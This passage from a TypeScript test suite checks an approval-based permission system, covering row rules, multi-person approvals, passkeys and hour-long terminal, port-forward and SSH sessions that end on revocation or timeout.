      expect(await f.op("owner", "site.rows_mutate", row)).toMatchObject({ ok: true });
    }
  };
  const rows = (f: Fixture, collection: string, who = "bot") =>
    f.op(who, "site.rows_list", { cardId, collection });
  const look = (f: Fixture, ops = DATA, who = "bot") =>
    f.op(who, "card.look", { cardId, ops, level: "control" });
  const count = async (f: Fixture, collection: string, who = "bot") => {
    const read = await rows(f, collection, who);
    return read.ok ? read.data.rows.length : read;
  };

  scenario("split approvers on rows and shared state", async (f) => {
    await withData(f);
    f.grant("garden", "kim");
    f.share(TWO, { level: "view", ops: ["site.rows_list"] });
    f.shareAll([
      {
        id: "state",
        targetId: cardId,
        targetKind: "card",
        level: "view",
        ops: ["site.kv_get"],
        requirements: [approval("owner"), approval("kim")],
      },
    ]);
    f.changed();
    const asked = await rows(f, "open");
    expect(asked).toMatchObject(asks);
    const page = (await f.view("kim", asked.askId!))!;
    expect(JSON.stringify(page.decision)).toContain("that view shows");
    await both(f, asked.askId);
    expect(await rows(f, "open")).toMatchObject({ askId: asked.askId });
    await f.approve("kim", asked.askId);
    expect(await count(f, "open")).toBe(1);
    expect(await count(f, "own")).toBe(0);
    expect(await f.op("bot", "site.kv_get", { cardId, key: "state" })).toMatchObject({ ok: true });
    expect((await f.op("bot", "site.visitors", { cardId })).ok).toBe(false);
  });

  for (const level of ["view", "use", "control"] as const)
    for (const limited of [false, true])
      scenario(`parity ${level} limited=${limited}`, async (f) => {
        await withData(f);
        const collections = {
          secret: { rules: { read: "control" } },
          own: { rules: { read: "author | control" } },
          mine: { rules: { read: "author" } },
          open: { rules: { read: "view" } },
          middle: { rules: { read: "use" } },
          closed: { rules: { read: "none" } },
        };
        const active = { kv: true, state: true, collections };
        expect(await f.op("owner", "site.configure", { cardId, active })).toMatchObject({ ok: true });
        f.unshare();
        f.grant("garden", "bot", { id: "writer" });
        f.changed();
        for (const collection of Object.keys(collections)) {
          const row = { cardId, collection, action: "create", id: "bot", data: { text: "by bot" } };
          expect(await f.op("bot", "site.rows_mutate", row)).toMatchObject({ ok: true });
        }
        const settings = { level, ops: limited ? ["site.rows_list"] : null };
        f.grant("garden", "bot", { id: "writer", ...settings });
        f.changed();
        const see = async () => {
          const result: Record<string, unknown> = {};
          for (const collection of Object.keys(collections)) {
            const read = await rows(f, collection);
            result[collection] = read.ok ? read.data : read.error?.code;
          }
          return result;
        };
        const plain = await see();
        f.grant("garden", "kim", { id: "writer" });
        f.share(TWO, settings);
        f.changed();
        const asked = await rows(f, "open");
        expect(asked).toMatchObject(asks);
        await both(f, asked.askId);
        expect(await see()).toEqual(plain);
      });

  for (const end of ["End", "hour", "lower", "pause"])
    scenario(`mixed share after ${end}`, async (f) => {
      await withData(f);
      f.grant("garden", "bot", { id: "plain", level: "view" });
      const asked = await look(f);
      await both(f, asked.askId);
      expect(await look(f)).toMatchObject({ ok: true });
      expect(await count(f, "own")).toBe(1);
      if (end === "End")
        expect(await f.op("bot", "card.look_end", { cardId, request: asked.askId })).toMatchObject({
          ok: true,
        });
      if (end === "hour") f.advance(HOUR);
      if (end === "lower") {
        f.share(TWO, { level: "use" });
        f.changed();
      }
      if (end === "pause") f.pause(true);
      expect(await count(f, "own")).toBe(0);
      expect(await count(f, "open")).toBe(1);
    });

  scenario("opening logs first leaves the data separate on both Sites", async (f) => {
    await withData(f);
    const first = cardId;
    const input = { cardId, ops: ["jobs.list"] };
    const asked = await f.op("bot", "card.look", input);
    await both(f, asked.askId);
    expect(await f.op("bot", "card.look", input)).toMatchObject({ ok: true });
    const data = await rows(f, "open");
    expect(data).toMatchObject(asks);
    await both(f, data.askId);
    expect(await count(f, "open")).toBe(1);
    await withData(f);
    expect(cardId).not.toEqual(first);
    expect(await rows(f, "open")).toMatchObject(asks);
  });

  describe("a row whose rule wants more than the call itself", () => {
    const SOME = `r${"0".repeat(32)}`;
    const CONTROL_ALONE = { id: "plain", level: "control", ops: null } as const;
    const change = (f: Fixture, more: object, who = "bot") =>
      f.op(who, "site.rows_mutate", { cardId, collection: "own", action: "delete", id: "own", ...more });
    const revision = async (f: Fixture, collection = "own") =>
      (await rows(f, collection, "owner")).data.rows[0].revision as string;
    const left = (f: Fixture, collection = "own") => count(f, collection, "owner");
    const changes = {
      delete: { action: "delete" },
      patch: { action: "patch", patch: { text: "new" } },
    } as const;

    for (const use of ["needs the approvals too", "alone"] as const)
      for (const [action, input] of Object.entries(changes))
        scenario(`asks for control to ${action} it, and use ${use}`, async (f) => {
          await withData(f);
          if (use === "alone") f.grant("garden", "bot", { id: "plain", level: "use" });
          f.changed();
          const call = { ...input, ifVersion: await revision(f) };
          const asked = await change(f, call);
          expect(asked).toMatchObject(asks);
          const page = JSON.stringify((await f.view("jo", asked.askId!))!.decision);
          expect(page).toContain("own");
          expect(page).not.toContain("of the owner");
          await f.approve("owner", asked.askId);
          expect(await change(f, call)).toMatchObject({ askId: asked.askId });
          await f.approve("jo", asked.askId);
          expect(await change(f, call)).toMatchObject({ ok: true });
          expect(await left(f)).toBe(action === "delete" ? 0 : 1);
          expect(f.requests()).toEqual(["consumed"]);
        });

    scenario("answers the same for a row that is not there", async (f) => {
      await withData(f);
      const seen = async (id: string) => {
        const asked = await change(f, { id, ifVersion: SOME });
        expect(asked).toMatchObject(asks);
        const { decision, text } = (await f.view("jo", asked.askId!))!;
        return JSON.stringify([Object.keys(asked), decision, text]).replaceAll(`"${id}"`, "ID");
      };
      const [there, missing] = [await seen("own"), await seen("nil")];
      expect(there.replace(/\bown\b|\bnil\b/g, "")).toBe(missing.replace(/\bown\b|\bnil\b/g, ""));
      const plain = [await change(f, {}), await change(f, { id: "nil" }), await change(f, { ifVersion: 1 })];
      expect(plain.map(({ askId, error }) => [askId, error?.code])).toEqual(
        plain.map(() => [undefined, "invalid"]),
      );
      expect(new Set(plain.map(({ error }) => error!.message)).size).toBe(1);
      expect(plain[0]!.error!.message).toContain("site.rows_list");
    });

    for (const [what, meanwhile, says] of [
      ["changed", changes.patch, "The row changed"],
      ["went", changes.delete, "No row own"],
    ] as const)
      scenario(`refuses the approved deletion of a row that ${what} meanwhile`, async (f) => {
        await withData(f);
        const call = { ifVersion: await revision(f) };
        const asked = await change(f, call);
        await both(f, asked.askId);
        expect(await change(f, meanwhile, "owner")).toMatchObject({ ok: true });
        const kept = await left(f);
        const done = await change(f, call);
        expect(done.askId).toBeUndefined();
        expect(done.error?.message).toContain(says);
        expect(await left(f)).toBe(kept);
        expect(f.requests()).toHaveLength(1);
      });

    scenario("refuses use alone, and the author asks nobody", async (f) => {
      await withData(f);
      f.unshare();
      f.grant("garden", "bot", { id: "plain", level: "use" });
      f.changed();
      const mine = { cardId, collection: "own", action: "create", id: "bots", data: { text: "by bot" } };
      expect(await f.op("bot", "site.rows_mutate", mine)).toMatchObject({ ok: true });
      for (const id of ["own", "nil"]) {
        const { error, askId } = await change(f, { id, ifVersion: SOME });
        expect([askId, error?.code]).toEqual([undefined, "refused"]);
        expect(error!.message).toContain("does not let you delete this row");
      }
      f.share(TWO);
      f.changed();
      expect(await change(f, { ...changes.patch, id: "bots" })).toMatchObject({ ok: true });
      expect(await change(f, { id: "bots" })).toMatchObject({ ok: true });
      expect(f.requests()).toEqual([]);
    });

    scenario("asks nobody for what no approval can give", async (f) => {
      await withData(f);
      const closed = { rules: { read: "view", update: "none", delete: "author" } };
      const active = { collections: { closed } };
      expect(await f.op("owner", "site.configure", { cardId, active })).toMatchObject({ ok: true });
      for (const input of Object.values(changes)) {
        const { error, askId } = await change(f, { ...input, collection: "closed", ifVersion: SOME });
        expect([askId, error?.code]).toEqual([undefined, "refused"]);
      }
      // No share at all: only what the gate says.
      expect((await change(f, { collection: "closed" }, "kim")).error?.message).not.toContain("rule of");
      expect(f.requests()).toEqual([]);
    });

    scenario("runs for control alone as before, without a version", async (f) => {
      await withData(f);
      f.unshare();
      f.grant("garden", "bot", CONTROL_ALONE);
      f.changed();
      expect(await change(f, {})).toMatchObject({ ok: true });
      expect(f.requests()).toEqual([]);
    });

    scenario("wants control to add a row where the rule says so", async (f) => {
      await withData(f);
      const active = { collections: { own: { rules: { create: "control" } } } };
      expect(await f.op("owner", "site.configure", { cardId, active })).toMatchObject({ ok: true });
      f.grant("garden", "bot", { id: "plain", level: "use" });
      f.changed();
      const add = { action: "create", id: "added", data: { text: "by bot" } };
      const asked = await change(f, add);
      await both(f, asked.askId);
      expect(await change(f, add)).toMatchObject({ ok: true });
    });

    scenario("takes the passkey of whose control needs one, without a version", async (f) => {
      await withData(f);
      f.grant("garden", "kim", { id: "use", level: "use" });
      f.grant("garden", "kim", { id: "control", needsPasskey: true });
      f.changed();
      const input = { cardId, collection: "own", action: "delete", id: "own" };
      const send = (passkey: boolean) => f.onPage("kim", null, "/op/site.rows_mutate", input, { passkey });
      expect(await send(false)).toMatchObject({ ok: false, error: { code: "passkey" } });
      expect(await left(f)).toBe(1);
      expect(await send(true)).toMatchObject({ ok: true });
      expect(f.requests()).toEqual([]);
    });

    for (const combined of [true, false])
      scenario(
        `asks the one approver of a share, with combined approvals ${combined ? "on" : "off"}`,
        async (f) => {
          await withData(f);
          f.unshare();
          f.flags.enabled = combined;
          f.grant("garden", "bot", { id: "use", level: "use" });
          f.grant("garden", "bot", { id: "control", asks: "owner" });
          f.changed();
          const call = { ifVersion: await revision(f) };
          expect((await change(f, {})).error?.message).toContain("ifVersion");
          const asked = await change(f, call);
          expect(asked).toMatchObject(asks);
          const yes = { answer: "approve", duration: "once", targetScope: "card", opScope: "op" };
          expect(await f.op("owner", "ask.answer", { askId: asked.askId, ...yes })).toMatchObject({
            ok: true,
          });
          expect(await change(f, call)).toMatchObject({ ok: true });
          expect(await left(f)).toBe(0);
        },
      );

    scenario("holds for a Site on a machine", async (f) => {
      await withData(f);
      f.grant("garden", "bot", { id: "plain", level: "use" });
      const own = { rules: { read: "author | control" } };
      const capabilities = { workload: { driver: "site" }, data: { collections: { own } } };
      putCard(f.sql, card("lan", { roomId: "garden", placeId: "box", capabilities }));
      cardId = "lan";
      f.changed();
      const call = { ifVersion: SOME };
      const asked = await change(f, call);
      expect(asked).toMatchObject(asks);
      expect(f.sites.inputs).toEqual([expect.objectContaining({ call: "getRow", args: ["own", "own"] })]);
      await both(f, asked.askId);
      expect(await change(f, call)).toMatchObject({ ok: true });
      const { call: last, args } = f.sites.inputs.at(-1) as { call: string; args: unknown[] };
      expect(last).toBe("writeRow");
      expect(args[0]).toMatchObject({
        guard: { caller: { level: "control" } },
        ifMatch: { kind: "revision", revision: SOME },
      });
    });
  });

  scenario("opens every entry for an hour, on one request, and says so", async (f) => {
    await withData(f);
    const asked = await rows(f, "secret");
    expect(asked).toMatchObject(asks);
    const seen = (await f.view("jo", asked.askId!))!;
    expect(seen.text).toMatch(/^look into the data of /);
    const says = seen.decision!.lines.map(({ text }) => text).join(" ");
    for (const part of [
      "of everybody",
      "who wrote them",
      "files themselves stay closed",
      "never an email address",
    ])
      expect(says).toContain(part);
    expect(says).not.toMatch(/logs|Jobs/);
    expect(JSON.stringify(seen.decision!.undo)).toContain("of other people");
    await both(f, asked.askId);
    for (const collection of ["secret", "own", "open"]) expect(await count(f, collection)).toBe(1);
    expect(await count(f, "mine")).toBe(0);
    expect(await f.op("bot", "site.kv_get", { cardId, key: "state" })).toMatchObject({ ok: true });
    for (const op of DATA.slice(2)) expect(await f.op("bot", op, { cardId }), op).toMatchObject({ ok: true });
    expect(f.requests()).toEqual(["consumed"]);
    // Only reads, and nothing of the inside: that is another request.
    const [{ revision: ifVersion }] = (await rows(f, "open")).data.rows;
    const row = { cardId, collection: "open", action: "delete", id: "open", ifVersion };
    expect(await f.op("bot", "site.rows_mutate", row)).toMatchObject(asks);
    expect(await f.op("bot", "site.export", { cardId })).toMatchObject(asks);
    expect(await f.op("bot", "jobs.list", { cardId })).toMatchObject(asks);
    f.advance(HOUR);
    expect(await rows(f, "open")).toMatchObject(asks);
  });

  describe("through a view", () => {
    const through = (f: Fixture, name: string, input: object, who = "jo") =>
      f.onPage(who, "view:map", "/op/" + name, { cardId, ...input });
    const shown = async (f: Fixture, who?: string) => {
      const seen: Record<string, unknown> = {};
      for (const collection of ["secret", "own", "open"]) {
        const read = await through(f, "site.rows_list", { collection }, who);
        seen[collection] = read.ok ? read.data.rows.length : read.error?.code;
      }
      return seen;
    };
    const removes = (f: Fixture, id = "own") =>
      through(f, "site.rows_mutate", { collection: "own", action: "delete", id });
    const view = (f: Fixture, wire: { level: string; ops?: readonly string[]; asks?: string }) => {
      f.sql.exec(
        "UPDATE wires SET level=?, ops=?, asks=? WHERE id='view:map'",
        wire.level,
        wire.ops ? JSON.stringify(wire.ops) : null,
        wire.asks ?? null,
      );
      f.changed();
    };
    const ALL = { secret: 1, own: 1, open: 1 };
    const FEW = { secret: "refused", own: 0, open: 1 };

    scenario("reads and changes rows at the level of the view", async (f) => {
      await withData(f);
      for (const ops of [undefined, ["site.rows_list", "site.rows_mutate"]]) {
        view(f, { level: "control", ...(ops && { ops }) });
        expect(await shown(f)).toEqual(ALL);
        view(f, { level: "use", ...(ops && { ops }) });
        expect(await shown(f)).toEqual(FEW);
        expect(await removes(f)).toMatchObject({ ok: false, error: { code: "refused" } });
      }
      const mine = { collection: "own", action: "create", id: "jos", data: { text: "by jo" } };
      expect(await through(f, "site.rows_mutate", mine)).toMatchObject({ ok: true });
      expect(await shown(f)).toEqual({ ...FEW, own: 1 });
      expect(await removes(f, "jos")).toMatchObject({ ok: true });
      view(f, { level: "control" });
      expect(await removes(f)).toMatchObject({ ok: true });
      expect(f.requests()).toEqual([]);
    });

    scenario("gives the person no more than they hold", async (f) => {
      await withData(f);
      f.grant("garden", "kim", { id: "use", level: "use" });
      f.changed();
      expect(await shown(f, "kim")).toEqual(FEW);
    });

    scenario("does not count what the view would have to ask for", async (f) => {
      await withData(f);
      view(f, { level: "control", asks: "owner" });
      f.sql.exec(
        `INSERT INTO wires (id, target_kind, target_id, who, level, ops, needs_passkey, asks, ends_at)
         SELECT 'view:use', target_kind, target_id, who, 'use', NULL, 0, NULL, NULL FROM wires WHERE id='view:map'`,
      );
      f.changed();
      expect(await shown(f)).toEqual(FEW);
      // A change can ask, for one version of the row. Until that yes, the row stays.
      expect(await removes(f)).toMatchObject({ ok: false, error: { code: "invalid" } });
      expect(await count(f, "own", "owner")).toBe(1);
      expect(f.requests()).toEqual([]);
    });

    scenario("asks at the page for what the view may do only with a yes", async (f) => {
      await withData(f);
      f.shareAll([
        { id: "view:map", targetId: KITSHN_ROOM_ID, who: "view:map", requirements: [{ kind: "page" }] },
        { id: "use", targetId: KITSHN_ROOM_ID, who: "view:map", level: "use", requirements: [] },
        { id: "jo", targetId: KITSHN_ROOM_ID, who: "jo", requirements: [] },
      ]);
      const [{ revision: ifVersion }] = (await rows(f, "own", "owner")).data.rows;
      const input = { cardId, collection: "own", action: "delete", id: "own", ifVersion };
      const more = { [PAGE_HEADER]: crypto.randomUUID(), [REQUEST_HEADER]: crypto.randomUUID() };
      const send = (yes?: string) =>
        f.onPage("jo", "view:map", "/op/site.rows_mutate", input, {
          more: { ...more, ...(yes && { [YES_HEADER]: yes }) },
        });
      const asked = await send();
      const { question } = asked.error as unknown as { question: { change: string } };
      expect(JSON.stringify(question)).toContain("own");
      expect(await count(f, "own", "owner")).toBe(1);
      expect(await send(question.change)).toMatchObject({ ok: true });
      expect(await count(f, "own", "owner")).toBe(0);
      expect(f.requests()).toEqual([]);
    });

    scenario("keeps what somebody approved for the view", async (f) => {
      await withData(f);
      f.shareAll([
        { id: "view:map", targetId: KITSHN_ROOM_ID, who: "view:map", requirements: [approval("owner")] },
        { id: "jo", targetId: KITSHN_ROOM_ID, who: "jo", requirements: [] },
      ]);
      const [{ revision: ifVersion }] = (await rows(f, "own", "owner")).data.rows;
      const remove = () =>
        through(f, "site.rows_mutate", { collection: "own", action: "delete", id: "own", ifVersion });
      const asked = await remove();
      expect(asked).toMatchObject(asks);
      await f.approve("owner", asked.askId);
      expect(await remove()).toMatchObject({ ok: true });
      expect(await count(f, "own", "owner")).toBe(0);
    });
  });

  scenario("ends with End, with the share, and never comes together with the logs", async (f) => {
    await withData(f);
    expect(await look(f, ["site.rows_list", "jobs.list"])).toMatchObject({
      ok: false,
      error: { code: "invalid", message: expect.stringContaining("look of its own") },
    });
    expect(await f.op("bot", "card.look", { cardId: "app", ops: ["site.rows_list"] })).toMatchObject({
      ok: false,
      error: { code: "invalid" },
    });
    expect(f.requests()).toEqual([]);
    for (const end of [
      (request: string) => f.op("bot", "card.look_end", { cardId, request }),
      () => {
        f.unshare();
        f.changed();
        f.share(TWO);
        f.changed();
      },
    ]) {
      const asked = await look(f);
      await both(f, asked.askId);
      expect(await look(f)).toMatchObject({ ok: true });
      expect(await count(f, "secret")).toBe(1);
      await end(asked.askId!);
      expect(await rows(f, "secret")).toMatchObject(asks);
    }
  });

  scenario("leaves an ordinary share as it is, and adds the rest once it is open", async (f) => {
    await withData(f);
    f.grant("garden", "bot", { id: "plain", level: "view" });
    expect(await count(f, "open")).toBe(1);
    expect(await count(f, "own")).toBe(0);
    expect(await rows(f, "secret")).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(f.requests()).toEqual([]);
    const asked = await look(f);
    await both(f, asked.askId);
    expect(await look(f)).toMatchObject({ ok: true });
    for (const collection of ["secret", "own", "open"]) expect(await count(f, collection)).toBe(1);
    expect(await count(f, "mine")).toBe(0);
  });

  for (const level of ["view", "use"] as const)
    scenario(`shows with ${level} and approvals what ${level} shows without them`, async (f) => {
      await withData(f);
      f.share(TWO, { level });
      f.changed();
      const asked = await rows(f, "open");
      expect(asked).toMatchObject(asks);
      const says = (await f.view("jo", asked.askId!))!.decision!.lines.map(({ text }) => text).join(" ");
      expect(says).toContain(`that ${level} shows, and who wrote them`);
      expect(says).not.toMatch(/of everybody|visitors/);
      await both(f, asked.askId);
      const see = async () => {
        const all = [];
        for (const collection of ["secret", "own", "mine", "open"]) {
          const read = await count(f, collection);
          all.push(typeof read === "number" ? read : read.error?.code);
        }
        return all;
      };
      const open = await see();
      expect(open).toEqual(["refused", 0, 0, 1]);
      // An owner alone gives the same share without approvals.
      f.unshare();
      f.changed();
      f.grant("garden", "bot", { level });
      expect(await see()).toEqual(open);
      expect(f.requests()).toEqual(["consumed"]);
    });

  scenario("a workflow run asks for each read by itself, at the level of its share", async (f) => {
    await withData(f);
    f.share(TWO, { who: "shop" });
    f.changed();
    const read = (collection: string) => f.as(CALLERS.repo.as!, "site.rows_list", { cardId, collection });
    const asked = await read("secret");
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    await both(f, asked.askId);
    expect((await read("secret")).data.rows).toHaveLength(1);
    expect(await read("own")).toMatchObject(asks);
  });

  scenario("asks nobody for a wrong input", async (f) => {
    await withData(f);
    expect(await f.op("bot", "site.rows_list", { cardId })).toMatchObject({ error: { code: "invalid" } });
    expect(
      await f.op("bot", "card.look", { cardId: "app", ops: ["jobs.list"], level: "view" }),
    ).toMatchObject({
      error: { code: "invalid" },
    });
    expect(f.requests()).toEqual([]);
  });

  scenario("a share for single operations cannot ask for more than it shows", async (f) => {
    await withData(f);
    f.share(TWO, { ops: ["site.rows_list"] });
    f.changed();
    expect(await look(f, ["site.rows_list"])).toMatchObject({ ok: false, error: { code: "refused" } });
    expect(f.requests()).toEqual([]);
    const asked = await rows(f, "open");
    const says = (await f.view("jo", asked.askId!))!.decision!.lines.map(({ text }) => text).join(" ");
    expect(says).toContain("that view shows");
  });

  scenario("nobody else reads on it", async (f) => {
    await withData(f);
    const asked = await look(f);
    await both(f, asked.askId);
    expect(await look(f)).toMatchObject({ ok: true });
    expect((await rows(f, "secret", "kim")).ok).toBe(false);
  });
});

describe("a terminal and other connections, for an hour", () => {
  const port = { workload: { driver: "port", hostname: "db.example.com", port: 5432, protocol: "tcp" } };
  const machine = (f: Fixture) => {
    machineOf(f);
    const at = { roomId: "garden", placeId: "box" } as const;
    putCard(f.sql, card("db", { ...at, capabilities: port as never }));
    putRoom(f.sql, { id: "attic", name: "Attic", parentRoomId: null });
    putCard(
      f.sql,
      card("diary", { roomId: "attic", placeId: "box", capabilities: { workload: { driver: "compose" } } }),
    );
    putJob(f.sql, {
      id: "import",
      placeId: "box",
      cardId: "tool",
      kind: "exec.run",
      caller: "kim",
      state: "running",
      progress: {},
      summary: "npm run import",
      createdAt: Date.now(),
      endedAt: null,
    });
    f.changed();
  };
  const CALLS: Readonly<Record<string, readonly [input: object, says: readonly string[]]>> = {
    "exec.forward": [{ cardId: "box", port: 5432 }, ["port 5432 of box", "no password"]],
    "ports.connect": [{ cardId: "db" }, ["port 5432 of box"]],
    "jobs.attach": [
      { cardId: "tool", jobId: "import" },
      ["npm run import", "can type into it", "stops getting its output", "can stop it"],
    ],
  };
  const open = async (f: Fixture, op = "exec.forward") => {
    const call = () => f.op("bot", op, { ...CALLS[op]![0], key: f.thumbprint });
    const asked = await call();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    const page = (await f.view("jo", asked.askId!))!.decision!;
    await both(f, asked.askId);
    const opened = await call();
    expect(opened, JSON.stringify(opened)).toMatchObject({ ok: true, data: { kind: "session" } });
    expect(await f.opens(opened.data)).toMatchObject({ ok: true });
    return { call, id: asked.askId!, page, ...(opened.data as { jobId: string; endsAt: number }) };
  };
  const revoked = (f: Fixture) =>
    currentProjection(f.sql)!.compileOffline(
      (graph) => revokedJobs(f.sql, graph, Date.now(), f.sessionHolds).get("box" as never) ?? [],
    );
  const inside = (f: Fixture) => openLooks(f.sql, Date.now());

  for (const [op, [{ cardId }, says]] of Object.entries(CALLS) as [string, [{ cardId: string }, string[]]][])
    scenario(`${op}: says what it reaches, opens once, and shows until when`, async (f) => {
      machine(f);
      const { call, id, page, endsAt } = await open(f, op);
      const text = page.lines.map((each) => each.text).join(" ");
      for (const part of ["You do not see what happens in it.", ...says]) expect(text).toContain(part);
      expect(page.access).toEqual({ ms: HOUR });
      expect(endsAt).toBeGreaterThan(Date.now() + HOUR - 60_000);
      expect(inside(f)).toMatchObject([{ id, caller: "bot", cardId, terminal: op, until: endsAt }]);
      // As often as they like, until the same end, and nothing to read.
      f.advance(HOUR / 2);
      const again = await call();
      expect(again, JSON.stringify(again)).toMatchObject({ ok: true, data: { endsAt } });
      expect(await f.opens(again.data)).toMatchObject({ ok: true });
      expect(f.requests()).toEqual(["consumed"]);
      expect(await f.op("bot", "jobs.list", { cardId })).toMatchObject(asks);
      expect(f.sessionHolds(id, endsAt - 1)).toBe(true);
      expect(f.sessionHolds(id, endsAt)).toBe(false);
    });

  scenario("kitshn ssh: names the user and what else runs as that user, with one certificate", async (f) => {
    const user = vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dev");
    machine(f);
    const sshPublicKey =
      "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl me@laptop";
    const call = () => f.op("bot", "exec.ssh", { cardId: "box", sshPublicKey, key: f.thumbprint });
    const asked = await call();
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    const page = (await f.view("jo", asked.askId!))!.decision!;
    const text = page.lines.map((each) => each.text).join(" ");
    for (const part of [
      "everything there that the user dev can",
      "become administrator",
      "its apps: app and 1 that not",
    ])
      expect(text).toContain(part);
    expect(text).not.toContain("diary");
    expect(JSON.stringify(page.undo)).toContain("connects box again");
    await both(f, asked.askId);
    const opened = await call();
    expect(opened, JSON.stringify(opened)).toMatchObject({
      ok: true,
      data: { user: "dev", cert: expect.stringContaining("ssh-ed25519-cert"), endsAt: expect.any(Number) },
    });
    // `kitshn ssh` makes a new key each time, and the approvals are not for one key.
    const other =
      "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIAABAgMEBQYHCAkKCwwNDg8QERITFBUWFxgZGhscHR4f other@laptop";
    const again = await f.op("bot", "exec.ssh", { cardId: "box", sshPublicKey: other, key: f.thumbprint });
    expect(again, JSON.stringify(again)).toMatchObject({ ok: true });
    user.mockRestore();
  });

  scenario("another port, another caller and the time after the hour ask again", async (f) => {
    machine(f);
    const { call, jobId } = await open(f);
    f.report(jobId, { kind: "start" });
    f.report(jobId, { kind: "exit", code: 0, signal: null });
    // Closed, and still open to come back.
    expect(inside(f)).toHaveLength(1);
    const forward = (port: number, who = "bot") =>
      f.op(who, "exec.forward", { cardId: "box", port, key: f.thumbprint });
    expect(await forward(5433)).toMatchObject(asks);
    expect((await forward(5432, "kim")).ok).toBe(false);
    f.advance(HOUR + 10);
    await f.settle();
    expect(await call()).toMatchObject(asks);
  });

  scenario("ends with a share that ends before the hour", async (f) => {
    machine(f);
    const until = Date.now() + 8 * 60_000;
    f.share(TWO, { endsAt: until });
    f.changed();
    const { endsAt } = await open(f);
    expect(endsAt).toBe(until);
    expect(lookEndsAt(f.sql, "box" as never, Date.now())).toEqual([until]);
  });

  scenario("one End closes everything that was opened on it", async (f) => {
    machine(f);
    const { call, id, jobId } = await open(f);
    f.report(jobId, { kind: "start" });
    const second = (await call()).data;
    expect(await f.opens(second)).toMatchObject({ ok: true });
    f.report(second.jobId, { kind: "start" });
    expect(await f.op("bot", "card.look_end", { cardId: "box", request: id })).toMatchObject({ ok: true });
    expect(revoked(f)).toEqual(expect.arrayContaining([jobId, second.jobId]));
    expect(await call()).toMatchObject(asks);
  });

  scenario("jobs attach asks nobody for a Job without output", async (f) => {
    machine(f);
    const attach = () => f.op("bot", "jobs.attach", { cardId: "tool", jobId: "import", key: f.thumbprint });
    f.sql.exec("UPDATE jobs SET kind='exec.forward' WHERE id='import'");
    expect(await attach()).toMatchObject({ ok: false, error: { code: "invalid" } });
    expect(f.requests()).toEqual([]);
    f.sql.exec("UPDATE jobs SET kind='action' WHERE id='import'");
    expect(await attach()).toMatchObject(asks);
  });

  scenario("jobs attach names the Job only to who may read it", async (f) => {
    machine(f);
    f.grant("garden", "jo", { id: "jo", ops: ["jobs.attach"] });
    f.changed();
    const asked = await f.op("bot", "jobs.attach", { cardId: "tool", jobId: "import", key: f.thumbprint });
    expect(asked, JSON.stringify(asked)).toMatchObject(asks);
    const text = JSON.stringify((await f.view("jo", asked.askId!))!.decision);
    expect(text).toContain("The Job: import");
    expect(text).not.toContain("npm run import");
  });

  const ends: Readonly<Record<string, (f: Fixture, id: string) => unknown>> = {
    "with End": (f, request) => f.op("bot", "card.look_end", { cardId: "box", request }),
    "with the share": (f) => (f.unshare(), f.changed()),
    "after the hour": async (f) => (f.advance(HOUR + 10), f.settle()),
  };
  for (const [how, end] of Object.entries(ends))
    scenario(`closes ${how}, for good`, async (f) => {
      machine(f);
      const { id, jobId } = await open(f);
      f.report(jobId, { kind: "start" });
      expect(revoked(f)).not.toContain(jobId);
      const now = Date.now();
      expect(lookEndsAt(f.sql, "box" as never, now)).toHaveLength(1);
      await end(f, id);
      expect(revoked(f)).toContain(jobId);
      expect(inside(f)).toEqual([]);
      f.share(TWO);
      f.changed();
      expect(f.sessionHolds(id, Date.now())).toBe(false);
    });

  scenario("a second login of the same person reuses the hour", async (f) => {
    machine(f);
    f.share(TWO, { who: "kim" });
    const input = { cardId: "box", port: 5432, key: f.thumbprint };
    const call = () => f.own("kim", "exec.forward", input);
    const asked = await call();
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    const first = await call();
    expect(first.ok).toBe(true);
    f.advance(2000);
    f.newLogin("kim");
    expect(await call()).toMatchObject({ ok: true, data: { endsAt: first.data.endsAt } });
  });

  scenario("a replacement caller machine asks again, even when the target is unchanged", async (f) => {
    machine(f);
    f.share(TWO, { who: "studio" });
    const call = (externalId: string) =>
      f.as({ verifier: "token", externalId }, "exec.forward", {
        cardId: "box",
        port: 5432,
        key: f.thumbprint,
      });
    const asked = await call("studio.access");
    expect(asked).toMatchObject(asks);
    await both(f, asked.askId);
    const first = await call("studio.access");
    expect(first.ok).toBe(true);
    machineOf(f, "new.access");
    f.changed();
    expect(await call("new.access")).toMatchObject(asks);
    expect((await f.opens(first.data)).ok).toBe(false);
  });

  scenario("a certificate failure leaves a reusable hour and explains the retry", async (f) => {
    vi.spyOn(ConnectBridge.prototype, "osUser").mockReturnValue("dev");
    machine(f);
    const sshPublicKey =
      "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIOMqqnkVzrm0SdG6UOoqKLsabgH5C9okWi0dh2l9GKJl me@laptop";
    const call = () => f.op("bot", "exec.ssh", { cardId: "box", sshPublicKey, key: f.thumbprint });
    const asked = await call();
    await both(f, asked.askId);
    f.failNextCertificate();
    const failed = await call();
    expect(failed.ok).toBe(false);
    expect(f.requests()).toEqual(["consumed"]);
    const until = inside(f)[0]!.until;
    expect(await call()).toMatchObject({ ok: true, data: { endsAt: until } });
    expect(failed.error?.message).toMatch(/retry|again/i);
  });

  scenario("an unopened Pass expires without moving the end", async (f) => {
    machine(f);
    const call = () => f.op("bot", "exec.forward", { cardId: "box", port: 5432, key: f.thumbprint });
    const asked = await call();
    await both(f, asked.askId);
    const grant = (await call()).data;
    f.advance(65000);
    expect((await f.opens(grant)).ok).toBe(false);
    const again = (await call()).data;
    expect(again.endsAt).toBe(grant.endsAt);
    expect((await f.opens(again)).ok).toBe(true);
  });

  scenario("jobs.attach and a different Job, a command, logs and a different operation", async (f) => {
    machine(f);
    putJob(f.sql, {
      id: "another",
      placeId: "box",
      cardId: "tool",
      kind: "exec.run",
      caller: "kim",
      state: "running",
      progress: {},
      summary: "npm run second",
      createdAt: Date.now(),
      endedAt: null,
    });
    await open(f, "jobs.attach");
    expect(
      await f.op("bot", "jobs.attach", { cardId: "tool", jobId: "another", key: f.thumbprint }),
    ).toMatchObject(asks);
